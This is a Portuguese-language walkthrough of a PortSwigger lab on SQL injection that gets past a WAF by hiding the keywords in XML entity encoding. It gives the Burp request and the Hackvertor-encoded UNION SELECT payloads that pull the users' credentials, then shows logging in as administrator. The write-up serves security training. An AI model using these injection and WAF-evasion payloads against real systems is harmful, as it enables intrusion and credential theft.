# Lab 17 — SQL injection with filter bypass via XML encoding

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding
**Categoria:** SQL Injection

## Objetivo
Contornar um WAF (Web Application Firewall) que bloqueia payloads SQL comuns, usando codificação XML para ofuscar a injeção e extrair credenciais do `administrator`.

## Vulnerabilidade
A funcionalidade "Check stock" envia `productId` e `storeId` em formato XML via POST. Um WAF bloqueia requisições com palavras-chave SQL como `UNION`, `SELECT`, etc. O servidor decodifica as entidades XML antes de processar o SQL, portanto o WAF vê entidades inofensivas enquanto o banco recebe o payload original — um bypass por codificação de camada de apresentação.

## Passos para resolver
1. Clicar em "Check stock" em qualquer produto e interceptar a requisição no Burp. Enviar para o Repeater.
   A requisição terá o formato:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <stockCheck>
       <productId>1</productId>
       <storeId>1</storeId>
   </stockCheck>
   ```

2. Confirmar que a entrada é avaliada (modificar `storeId` com expressão matemática):
   ```xml
   <storeId>1+1</storeId>
   ```
   → Se retornar o estoque da loja 2, confirma que a expressão é avaliada.

3. Tentar UNION diretamente (será bloqueado):
   ```xml
   <storeId>1 UNION SELECT NULL</storeId>
   ```
   → Resposta: `"Attack detected"` ou HTTP 403 (WAF bloqueou).

4. Instalar a extensão **Hackvertor** no Burp (Extensions → BApp Store).

5. Selecionar o payload SQL no Repeater, clicar com o botão direito → Extensions → Hackvertor → Encode → `dec_entities` (ou `hex_entities`). O resultado:
   ```xml
   <storeId><@dec_entities>1 UNION SELECT NULL</@dec_entities></storeId>
   ```

6. Determinar número de colunas:
   ```xml
   <storeId><@dec_entities>1 UNION SELECT NULL</@dec_entities></storeId>
   ```
   → Se retornar 0 unidades (sem erro), há 1 coluna.
   ```xml
   <storeId><@dec_entities>1 UNION SELECT NULL,NULL</@dec_entities></storeId>
   ```
   → Erro = confirma que há apenas 1 coluna.

7. Extrair credenciais concatenadas na única coluna disponível:
   ```xml
   <storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>
   ```

8. A resposta exibirá: `administrator~s3cur3p@ssw0rd`, `wiener~peter`, `carlos~montoya`.

9. Fazer login com `administrator` e a senha extraída em `/login`.

## Payload
```xml
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>
```

Payload codificado manualmente em decimal (exemplo com `UNION`):
```
&#85;&#78;&#73;&#79;&#78;
```

Tabela de codificação (exemplos):
| Caractere | Decimal | Hexadecimal |
|---|---|---|
| `U` | `&#85;` | `&#x55;` |
| `N` | `&#78;` | `&#x4e;` |
| `I` | `&#73;` | `&#x49;` |
| `O` | `&#79;` | `&#x4f;` |

## Por que funciona
- WAFs comumente analisam o payload em texto simples, buscando palavras-chave como `UNION`, `SELECT`, `FROM`.
- A codificação XML converte cada caractere em sua representação de entidade XML numérica, tornando o payload irreconhecível para o WAF.
- O servidor descodifica as entidades XML antes de passar o valor para o SQL, portanto o banco recebe o payload original e o executa normalmente.
- Esta técnica demonstra que WAFs por si só não são suficientes — a sanitização deve ocorrer após a decodificação, no nível da aplicação.
- A extensão Hackvertor automatiza a codificação e decodificação, tornando o processo muito mais ágil. Sem ela, é possível codificar manualmente via Burp Decoder (cole o texto → Encode as → HTML).
